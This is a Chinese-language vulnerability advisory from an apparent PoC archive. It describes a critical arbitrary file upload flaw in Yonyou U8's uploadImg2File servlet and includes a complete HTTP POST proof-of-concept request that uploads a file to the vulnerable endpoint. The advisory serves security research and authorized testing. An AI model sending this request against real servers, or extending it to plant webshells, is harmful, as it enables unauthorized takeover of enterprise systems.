---
title: 用友U8 uploadImg2File 任意文件上传
cve: ''
severity: 严重
type: 文件上传
vendor: 用友
product: 用友U8
published: '2024-07-10'
poc: Public
language: http
source: https://gobysec.net/updates#Yongyou
biupoc_url: https://poc.biu.life/ti/Zc8H7t48utjcf5JGeRuUIdcIlG0vbnwEEC9Iek-Nvg-RCw5OE8_BfpBL3KHAKt9MvmKS8UmqVkYhttmPEfcqA0BbDBtD
references:
- https://gobysec.net/updates#Yongyou
---

# 用友U8 uploadImg2File 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Zc8H7t48utjcf5JGeRuUIdcIlG0vbnwEEC9Iek-Nvg-RCw5OE8_BfpBL3KHAKt9MvmKS8UmqVkYhttmPEfcqA0BbDBtD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：用友U8
- **收录日期**：2024-07-10
- **PoC 状态**：Public

## 描述

用友U8+ 是用友网络科技股份有限公司旗下一款成长型企业构建精细管理、产业链协同、社交化运营为一体的企业互联网经营管理平台。用友U8 uploadImg2File 存在文件上传漏洞。攻击者可通过该漏洞在服务器端上传恶意文件，获取服务器权限，进而控制整个web服务器。

## PoC

```http
POST /hrss/servlet/uploadImg2File HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 185
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryhedgunua
Cookie: 
Accept-Encoding: gzip

------WebKitFormBoundaryhedgunua
Content-Disposition: form-data; name="file"; filename="wxym.jpg"
Content-Type: application/octet-stream

43814
------WebKitFormBoundaryhedgunua--
```

独立文件：[`pocs/2024/2024_用友u8-uploadimg2file-任意文件上传.http`](../../pocs/2024/2024_用友u8-uploadimg2file-任意文件上传.http)


## 参考链接

- https://gobysec.net/updates#Yongyou
